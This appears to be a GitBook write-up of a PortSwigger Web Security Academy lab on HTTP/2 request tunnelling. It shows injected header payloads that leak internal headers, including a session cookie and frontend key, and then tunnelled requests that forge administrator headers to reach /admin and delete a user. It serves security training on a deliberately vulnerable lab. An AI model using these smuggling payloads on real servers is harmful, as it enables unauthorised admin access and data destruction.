---
title: "Bypass Access Controls via HTTP 2 Tunneling | PortSwigger"
description: >-
  Bypass Access Controls via HTTP 2 Tunneling notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Bypass Access Controls via HTTP 2 Tunneling

### Bypassing Access Controls via HTTP/2 Request Tunnelling

{% embed URL="https://portswigger.net/web-security/request-smuggling/advanced/request-tunnelling/lab-request-smuggling-h2-bypass-access-controls-via-request-tunnelling" %}

#### **Description of Lab**

This lab is vulnerable to the  request smuggling  because the frontal server downgrades HTTP/2 requests to HTTP/1 while miscleaning incoming header names. /
To solve the lab, you must access the admin panel located at **/admin** as administrator, then delete user **carlos**.

The front server does not reuse the connection with the internal server, so it is not vulnerable to the classic  request smuggling  attacks. On the other hand, he remains exposed to the **Tunning HTTP/2**.

#### **Study of Server Behavior**

First, insert a custom header, for example:

{% code title="Name:" %}
```http
Test: Testing
Host: jord4n.pro
Value:
```
{% endcode %}

<pre class="language-HTTP" data-title="Value:"><code class="lang-HTTP"><strong>value
</strong></code></pre>

<figure><img src="../../.gitbook/assets/{02EEF99B-E4B8-44D9-B392-1930926643C7}.png" alt=""><figcaption></figcaption></figure>

The server then returns an error, indicating that the header is injectable.

<figure><img src="../../.gitbook/assets/{6CD118FF-6685-4DD2-9BDC-245E756576B0}.png" alt=""><figcaption></figcaption></figure>

Then if we put in the search engine something like:

{% code title="Name" %}
```http
Test: testing
Content-Length: 100

search=testing
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{8B7E0FDC-57D6-4207-9384-EEF88569A778}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{611419D9-7309-45E6-ACA2-0A358C186459}.png" alt="" width="316"><figcaption></figcaption></figure>

the front server is confused because of this additional header. /
By increasing the **Content-Length** to about **150**, the server returns internal headers:

```http
cookie: session=hGFEdnaCHTLJR2gv68Qj600nBECAmCeL
X-SSL-VERIFIED: 0
X-SSL-CLIENT-CN: null
X-FRONTEND-KEY: 7732064356452682
```

<figure><img src="../../.gitbook/assets/{0C23708B-B47F-457F-8A9A-4CE68702C014}.png" alt=""><figcaption></figcaption></figure>

#### **Construction of Tunneled Request**

A new sequence of headers is now being injected:

```http
Test: testing

GET /admin HTTP/1.1
Host: 0a4d00060452b3308271d30100b100ec.web-security-academy.net
X-SSL-VERIFIED: 1
X-SSL-CLIENT-CN: administrator
X-FRONTEND-KEY: 7732064356452682


```

To enable the tunneling to function properly, the correct method (HEAD or GET as appropriate) and the desired route are placed.

<figure><img src="../../.gitbook/assets/{1D9C6CC5-B1B4-43D7-9F2A-F9FF11F9088F}.png" alt=""><figcaption></figcaption></figure>

The administration panel is then accessed, where users **wiener** and **carlos** appear.

<figure><img src="../../.gitbook/assets/{AD63DC03-93A1-4F32-8FF1-106F1CB19326}.png" alt=""><figcaption></figcaption></figure>

#### **Deletion of the User**

The deletion is done by sending a similar tunneled request:

```http
Test: testing

GET /admin/delete?username=carlos HTTP/1.1
Host: 0a4d00060452b3308271d30100b100ec.web-security-academy.net
X-SSL-VERIFIED: 1
X-SSL-CLIENT-CN: administrator
X-FRONTEND-KEY: 7732064356452682


```
